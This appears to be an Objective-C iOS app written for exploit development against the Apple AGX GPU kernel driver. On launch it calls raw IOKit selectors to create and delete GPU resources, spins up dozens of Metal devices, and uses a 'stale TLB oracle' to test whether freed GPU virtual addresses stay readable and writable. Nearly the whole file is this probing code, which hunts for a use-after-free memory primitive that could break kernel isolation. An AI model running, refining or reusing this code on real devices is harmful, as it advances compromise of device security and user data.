#import <UIKit/UIKit.h>
#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurfaceRef.h>
#import <objc/runtime.h>
#import <objc/message.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <pthread.h>
#include <mach/mach.h>
#include <mach/vm_region.h>
#include <dispatch/dispatch.h>
#include "/tmp/sptm_parallel/steal_gart/mtl_multi_gart.h"
#include "/tmp/sptm_parallel/probe_oracle/stale_tlb_oracle.h"

#define ST_TIMEOUT(ms) do { (void)0; } while(0)

typedef struct {
    io_connect_t conn;
    uint32_t sel;
    uint64_t sIn[8]; uint32_t sInCnt;
    uint8_t stIn[0x440]; size_t stInSz;
    uint64_t sOut[8]; uint32_t sOutCnt;
    uint8_t stOut[0x400]; size_t stOutSz;
    kern_return_t kr;
    dispatch_semaphore_t sem;
} CallJob;

static void *callWorker(void *p) {
    CallJob *j = (CallJob*)p;
    uint32_t sOutCnt = j->sOutCnt;
    size_t stOutSz = j->stOutSz;
    j->kr = IOConnectCallMethod(j->conn, j->sel,
                                j->sInCnt ? j->sIn : NULL, j->sInCnt,
                                j->stInSz ? j->stIn : NULL, j->stInSz,
                                sOutCnt ? j->sOut : NULL, &sOutCnt,
                                stOutSz ? j->stOut : NULL, &stOutSz);
    j->sOutCnt = sOutCnt; j->stOutSz = stOutSz;
    dispatch_semaphore_signal(j->sem);
    return NULL;
}

static int doCall(io_connect_t conn, uint32_t sel, const uint64_t *sIn, uint32_t sInCnt,
                  const void *stIn, size_t stInSz, uint32_t wantOutSz, CallJob *outRes, int timeoutMs) {
    CallJob *j = (CallJob*)calloc(1, sizeof(CallJob));
    j->conn = conn; j->sel = sel;
    if (sIn && sInCnt) memcpy(j->sIn, sIn, sInCnt * 8);
    j->sInCnt = sInCnt;
    if (stIn && stInSz) { memcpy(j->stIn, stIn, stInSz > sizeof(j->stIn) ? sizeof(j->stIn) : stInSz); }
    j->stInSz = stInSz;
    j->sOutCnt = 0;
    j->stOutSz = wantOutSz;
    j->sem = dispatch_semaphore_create(0);
    pthread_t th;
    if (pthread_create(&th, NULL, callWorker, j) != 0) { free(j); return -99; }
    pthread_detach(th);
    long w = dispatch_semaphore_wait(j->sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)timeoutMs * NSEC_PER_MSEC));
    if (w != 0) {
        // leak intentionally on timeout, never touch j again
        return -1;
    }
    if (outRes) *outRes = *j;
    int kr = j->kr;
    free(j);
    return kr == 0 ? 0 : -2;
}
#define krOf(res) ((res).kr)

static NSString* kWarmSrc = @R"MSL(
#include <metal_stdlib>
using namespace metal;
kernel void warm_store(const device uint64_t* addrs [[buffer(0)]],
                       constant uint32_t& base [[buffer(1)]],
                       constant uint32_t& count [[buffer(2)]],
                       uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    device atomic_uint* p = (device atomic_uint*)(uintptr_t)addrs[tid];
    atomic_exchange_explicit(p, base + tid, memory_order_relaxed);
}
)MSL";

static id<MTLComputePipelineState> getPso(id<MTLDevice> dev) {
    NSError *err = nil;
    id<MTLLibrary> lib = [dev newLibraryWithSource:kWarmSrc options:nil error:&err];
    if (!lib) { printf("lib err=%s\n", err.localizedDescription.UTF8String); fflush(stdout); return nil; }
    return [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"warm_store"] error:&err];
}

static int gpuWarmToVA(id<MTLDevice> dev, id<MTLCommandQueue> q, id<MTLComputePipelineState> pso,
                       const uint64_t *vas, uint32_t count, uint32_t warmBase, id<MTLResource> decl, id<MTLResidencySet> rs) {
    id<MTLBuffer> ab = [dev newBufferWithLength:4096 options:MTLResourceStorageModeShared];
    memcpy(ab.contents, vas, count * 8);
    id<MTLCommandBuffer> cb = [q commandBuffer];
    id<MTLComputeCommandEncoder> e = [cb computeCommandEncoder];
    [e setComputePipelineState:pso];
    [e setBuffer:ab offset:0 atIndex:0];
    [e setBytes:&warmBase length:4 atIndex:1];
    uint32_t n = count;
    [e setBytes:&n length:4 atIndex:2];
    if (decl) [e useResource:decl usage:MTLResourceUsageWrite];
    [e dispatchThreads:MTLSizeMake(count,1,1) threadsPerThreadgroup:MTLSizeMake(count,1,1)];
    [e endEncoding];
    if (rs) [cb useResidencySet:rs];
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [cb addCompletedHandler:^(id<MTLCommandBuffer> b){ (void)b; dispatch_semaphore_signal(sem); }];
    [cb commit];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 500*NSEC_PER_MSEC)) != 0) return 0;
    return cb.status == MTLCommandBufferStatusCompleted ? 1 : 0;
}

static void test_multi_device(id<MTLDevice> sysDev) {
    printf("[T1] Multi-instance native MTLDevice test (4 -> 64)\n"); fflush(stdout);
    void *ptrs[64] = {0};
    uint32_t made4 = MTLMG_CreateDevices(4, ptrs);
    printf("[T1] created=%u (of 4)\n", made4); fflush(stdout);
    uint64_t baseVa[8]; int nb = 0;
    for (uint32_t i = 0; i < made4; i++) {
        id<MTLDevice> d = (__bridge id<MTLDevice>)ptrs[i];
        id<MTLBuffer> b = [d newBufferWithLength:65536 options:MTLResourceStorageModeShared];
        uint32_t conn = MTLMG_DeviceConnect(i);
        id<MTLCommandQueue> q = (__bridge id<MTLCommandQueue>)MTLMG_DeviceQueue(i);
        printf("[T1]   dev[%u]=%p q=%p conn=0x%x bufVA=0x%llx\n", i, (__bridge void*)d, (__bridge void*)q, conn, (unsigned long long)b.gpuAddress);
        fflush(stdout);
        if (nb < 8) baseVa[nb++] = b.gpuAddress;
    }
    if (made4 > 0) {
        // verify bare-VA oracle on dev[0] and dev[1] with plain MTLBuffer CPU warm (same device context!)
        for (uint32_t di = 0; di < made4 && di < 2; di++) {
            id<MTLDevice> d = (__bridge id<MTLDevice>)ptrs[di];
            id<MTLCommandQueue> q = (__bridge id<MTLCommandQueue>)MTLMG_DeviceQueue(di);
            __weak id<MTLBuffer> wb = nil;
            uint64_t bva = 0;
            @autoreleasepool {
                id<MTLBuffer> b = [d newBufferWithLength:65536 options:MTLResourceStorageModeShared];
                wb = b; bva = b.gpuAddress;
                volatile uint32_t *cp = (volatile uint32_t*)b.contents;
                for (int pg=0; pg<4; pg++) cp[pg*4096] = 0x5A5A0000u + pg;
                uint64_t vas[4]; for (int k=0;k<4;k++) vas[k] = bva + k*16384;
                STO_ProbeResult pre = STO_ProbeExternalVA(vas, 4, 0x5A5A0000u, (__bridge void*)q, 300, 0);
                printf("[T1] dev%u pre-release CPU-warm bare read: warm=%u zero=%u oth=%u\n", di, pre.readWarmPages, pre.readZeroPages, pre.readOtherPages);
                fflush(stdout);
            }
            STO_ProbeResult post = STO_ProbeExternalVA((uint64_t[]){bva,bva+16384,bva+32768,bva+49152}, 4, 0x5A5A0000u, (__bridge void*)q, 300, 0);
            printf("[T1] dev%u post-release (weakNil=%d) bare read: warm=%u zero=%u oth=%u\n", di, wb==nil, post.readWarmPages, post.readZeroPages, post.readOtherPages);
            fflush(stdout);
        }
    }
    MTLMG_ReleaseAll();
    printf("[T1] released 4. Now trying up to 64 instances...\n"); fflush(stdout);
    uint32_t made64 = MTLMG_CreateDevices(64, ptrs);
    uint32_t distinctConns = 0;
    uint32_t firstConn = made64 ? MTLMG_DeviceConnect(0) : 0;
    for (uint32_t i = 0; i < made64; i++) {
        uint32_t c = MTLMG_DeviceConnect(i);
        // check unique
        BOOL dup = NO;
        for (uint32_t j = 0; j < i; j++) if (MTLMG_DeviceConnect(j) == c) dup = YES;
        if (!dup) distinctConns++;
    }
    printf("[T1] created64=%u distinctConns=%u firstConn=0x%x lastConn=0x%x\n", made64, distinctConns, firstConn, made64 ? MTLMG_DeviceConnect(made64-1) : 0);
    fflush(stdout);
    MTLMG_ReleaseAll();
}

// Probe resource created via raw sel (iOS type=1 sel 8 / del sel 9) on a given queue/device
static void test_raw_res_stale(io_connect_t conn, uint32_t selNew, uint32_t selDel,
                               id<MTLDevice> warmDev, id<MTLCommandQueue> warmQ, id<MTLComputePipelineState> pso,
                               id<MTLResidencySet> rsDummy, const char *label) {
    printf("\n[RES] === %s conn=0x%x newSel=%u delSel=%u ===\n", label, conn, selNew, selDel); fflush(stdout);
    uint8_t rIn[0x68]; memset(rIn, 0, sizeof(rIn));
    *(uint64_t*)(rIn + 0x48) = 0x10000; // length = 64KB
    CallJob cj;
    int rc = doCall(conn, selNew, NULL, 0, rIn, 0x68, 0x200, &cj, 3000);
    printf("[RES] new rc=%d kr=0x%x stOutSz=%zu\n", rc, rc==0 ? 0 : (rc==-2 ? 0 : 0), cj.stOutSz);
    if (rc != 0) {
        // redo properly to get kr printed (doCall returns -2 when kr!=0 and fills cj on non-timeout)
        if (rc == -2) printf("[RES] new kr=0x%x\n", (uint32_t)cj.kr);
        fflush(stdout);
        return;
    }
    uint64_t f00 = *(uint64_t*)&cj.stOut[0x00];
    uint64_t f08 = *(uint64_t*)&cj.stOut[0x08];
    uint64_t f10 = *(uint64_t*)&cj.stOut[0x10];
    uint64_t f20 = *(uint64_t*)&cj.stOut[0x20];
    uint64_t f50 = *(uint64_t*)&cj.stOut[0x50];
    uint32_t rid = *(uint32_t*)&cj.stOut[0x24];
    uint32_t sel2out = 0;
    (void)sel2out;
    printf("[RES] fields: +0=%#llx +8=%#llx +0x10=%#llx +0x20=%#llx rid(+0x24)=%u len(+0x50)=%#llx\n",
           (unsigned long long)f00, (unsigned long long)f08, (unsigned long long)f10, (unsigned long long)f20, rid, (unsigned long long)f50);
    fflush(stdout);

    // Candidate VA bases to test: f00 and (f00 + 0x18000)? and f08, f10
    uint64_t candBases[4] = { f00, f08, f10, (f00 & ~0xffffULL) };
    for (int ci = 0; ci < 4; ci++) {
        uint64_t cb = candBases[ci];
        if (cb < 0x100000000ULL || cb > 0x1000000000000ULL) continue; // only plausible GPU VAs
        uint64_t vas[4]; for (int k=0;k<4;k++) vas[k] = cb + k*16384;
        // 1) CPU write via f08 (dataBytes) with canary 0x22220000 and probe
        uint32_t baseW = 0x22220000u;
        volatile uint32_t *cpup = (volatile uint32_t*)f08;
        if (f08 && f08 < 0x10000000000ULL) {
            // don't dereference blindly on device! CPU pointer from kernel shared region is normally valid, but use vm_read_overwrite to be 100% safe
            vm_size_t outSz = 0;
            uint32_t tmp[1] = {0};
            vm_address_t data = 0;
            // Just try mach_vm_read via mach_vm_region check first
            vm_address_t addr = f08; vm_size_t size = 0x1000; natural_t depth = 0;
            struct vm_region_basic_info_64 info; mach_msg_type_number_t cnt = VM_REGION_BASIC_INFO_COUNT_64;
            kern_return_t vkr = vm_region_64(mach_task_self(), &addr, &size, VM_REGION_BASIC_INFO_64, (vm_region_info_t)&info, &cnt, (mach_port_t*)&depth);
            if (vkr == KERN_SUCCESS) {
                for (int pg=0; pg<4; pg++) ((volatile uint32_t*)f08)[pg*4096] = baseW + pg;
                STO_ProbeResult r = STO_ProbeExternalVA(vas, 4, baseW, (__bridge void*)warmQ, 300, 0);
                printf("[RES] cand VA=%#llx after CPU write: probe comp=%d warm=%u zero=%u oth=%u\n", (unsigned long long)cb, r.completed, r.readWarmPages, r.readZeroPages, r.readOtherPages);
                fflush(stdout);
            } else {
                printf("[RES] f08=%#llx not mapped in CPU (vm_region kr=%x), skipping CPU write\n", (unsigned long long)f08, vkr);
            }
            (void)cpup; (void)tmp; (void)outSz; (void)data;
        }
        // 2) GPU warm via Metal queue without decl, then with rsDummy, then probe
        if (pso) {
            int g = gpuWarmToVA(warmDev, warmQ, pso, vas, 4, 0x33330000u, nil, nil);
            STO_ProbeResult r = STO_ProbeExternalVA(vas, 4, 0x33330000u, (__bridge void*)warmQ, 300, 0);
            printf("[RES] cand VA=%#llx after GPU bare store(g=%d): probe warm=%u zero=%u oth=%u\n", (unsigned long long)cb, g, r.readWarmPages, r.readZeroPages, r.readOtherPages);
            fflush(stdout);
        }
    }

    // Delete resource via raw selector and probe f00 again!
    uint64_t vas0[4]; for (int k=0;k<4;k++) vas0[k] = f00 + k*16384;
    uint64_t inScalar[1] = { rid };
    CallJob dj; memset(&dj, 0, sizeof(dj));
    rc = doCall(conn, selDel, inScalar, 1, NULL, 0, 0, &dj, 3000);
    printf("[RES] DEL sel=%u rid=%u rc=%d\n", selDel, rid, rc); fflush(stdout);
    if (rc == -2) printf("[RES] DEL kr=0x%x\n", (uint32_t)dj.kr);
    if (pso) {
        STO_ProbeResult r = STO_ProbeExternalVA(vas0, 4, 0x33330000u, (__bridge void*)warmQ, 300, 0);
        printf("[RES] post-del probe on f00 (warm=0x33330000): comp=%d warm=%u zero=%u oth=%u gwV=%u\n", r.completed, r.readWarmPages, r.readZeroPages, r.readOtherPages, r.guardWriteVerified);
        fflush(stdout);
    }
}

static void run_all_tests() {
    @autoreleasepool {
        setbuf(stdout, NULL);
        printf("=== PO_STALE BEGIN ===\n"); fflush(stdout);
        // Sanity: system version check print
        printf("iOS version: %s\n", UIDevice.currentDevice.systemVersion.UTF8String); fflush(stdout);
        io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
        io_connect_t qc = 0;
        kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &qc);
        printf("[T] open type=1 conn=0x%x kr=0x%x\n", qc, kr); fflush(stdout);
        if (kr == 0 && qc) {
            uint8_t qIn[0x410]; memset(qIn, 0, sizeof(qIn));
            uint8_t qOut[0x40]; memset(qOut, 0, sizeof(qOut)); size_t qOutSz = 16;
            kr = IOConnectCallMethod(qc, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
            uint64_t qid = *(uint64_t*)qOut;
            uint64_t nsIn[2] = { 0x100, 0x28 };
            uint8_t nOut[16]; memset(nOut, 0, 16); size_t nOutSz = 16;
            IOConnectCallMethod(qc, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
            uint64_t nqId = *(uint32_t*)&nOut[8];
            uint64_t bIn[2] = { qid, nqId };
            kr = IOConnectCallMethod(qc, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
            printf("[T] queue qid=%llu nqId=%llu bind kr=0x%x\n", (unsigned long long)qid, (unsigned long long)nqId, kr); fflush(stdout);

            uint32_t candIds[16]; int ncand = 0;
            uint64_t pairs[10][2] = {
                {0x10000, 0}, {0x10000, 1}, {0x10000, 2}, {0x10000, 0x10},
                {1, 0x10000}, {0x100, 0x10000}, {0, 0x10000}, {0x100, 0},
                {0x10, 0x10000}, {0x1000, 0x10000}
            };
            for (int pi = 0; pi < 10; pi++) {
                uint64_t *si = (uint64_t*)calloc(2, 8); si[0] = pairs[pi][0]; si[1] = pairs[pi][1];
                uint8_t *so = (uint8_t*)calloc(1, 16);
                __block kern_return_t k12 = 0x12345678;
                __block uint64_t hOut = 0; __block uint32_t idOut = 0;
                dispatch_semaphore_t sem = dispatch_semaphore_create(0);
                dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
                    uint8_t soLocal[16]; size_t sz = 16;
                    kern_return_t kk = IOConnectCallMethod(qc, 12, si, 2, NULL, 0, NULL, NULL, soLocal, &sz);
                    memcpy(so, soLocal, 16); k12 = kk;
                    dispatch_semaphore_signal(sem);
                });
                long w = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 1500*NSEC_PER_MSEC));
                if (w == 0) {
                    hOut = *(uint64_t*)so; idOut = *(uint32_t*)&so[8];
                    // also try id at +0 (low 32 of hOut) or +12
                    printf("[T] sel12 { %#llx, %#llx } -> kr=0x%x out0=%#llx id8=%u id12=%u\n", (unsigned long long)pairs[pi][0], (unsigned long long)pairs[pi][1], (uint32_t)k12, (unsigned long long)hOut, idOut, *(uint32_t*)&so[12]); fflush(stdout);
                    if (k12 == 0) {
                        candIds[ncand++] = idOut;
                        candIds[ncand++] = (uint32_t)hOut;
                    }
                    free(si); free(so);
                } else {
                    printf("[T] sel12 { %#llx, %#llx } -> TIMEOUT\n", (unsigned long long)pairs[pi][0], (unsigned long long)pairs[pi][1]); fflush(stdout);
                    free(si); free(so);
                    break;
                }
            }

            // For any candidates found, try submit rec with them
            for (int ci = 0; ci < ncand; ci += 2) {
                uint32_t idA = candIds[ci], idB = candIds[ci+1];
                for (int sub = 0; sub < 2; sub++) {
                    uint8_t rec[0x40]; memset(rec, 0, sizeof(rec));
                    if (sub == 0) { *(uint32_t*)(rec+0) = idA; *(uint32_t*)(rec+4) = idB; }
                    else { *(uint32_t*)(rec+0) = idA; *(uint32_t*)(rec+4) = idA; }
                    __block kern_return_t kr25 = 0x12345678; __block uint64_t o0 = 0;
                    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
                    uint64_t *siCopy = (uint64_t*)calloc(4, 8); siCopy[0]=qid; siCopy[2]=1; siCopy[3]=0x40;
                    uint8_t *rcCopy = (uint8_t*)calloc(1, 0x40); memcpy(rcCopy, rec, 0x40);
                    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
                        uint64_t so[2] = {0}; uint32_t soc = 1;
                        kern_return_t k = IOConnectCallMethod(qc, 25, siCopy, 4, rcCopy, 0x40, so, &soc, NULL, NULL);
                        kr25 = k; o0 = so[0];
                        dispatch_semaphore_signal(sem); free(siCopy); free(rcCopy);
                    });
                    long w = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 2*NSEC_PER_SEC));
                    printf("[T] submit idA=%u idB=%u sub=%d -> %s kr=0x%x status=%llu\n", idA, idB, sub, w!=0?"TIMEOUT":"RET", (uint32_t)kr25, (unsigned long long)o0); fflush(stdout);
                }
            }
        }
        printf("=== PO_STALE DONE ===\n"); fflush(stdout);
    }
}

@interface AppDelegate : UIResponder <UIApplicationDelegate>
@end
@implementation AppDelegate
- (BOOL)application:(UIApplication *)application didFinishLaunchingWithOptions:(NSDictionary *)opts {
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        run_all_tests();
        usleep(300 * 1000);
        exit(0);
    });
    return YES;
}
- (UISceneConfiguration *)application:(UIApplication *)application configurationForConnectingSceneSession:(UISceneSession *)session options:(UISceneConnectionOptions *)options {
    return [[UISceneConfiguration alloc] initWithName:@"Default" sessionRole:session.role];
}
@end

int main(int argc, char **argv) { @autoreleasepool { return UIApplicationMain(argc, argv, nil, NSStringFromClass(AppDelegate.class)); } }
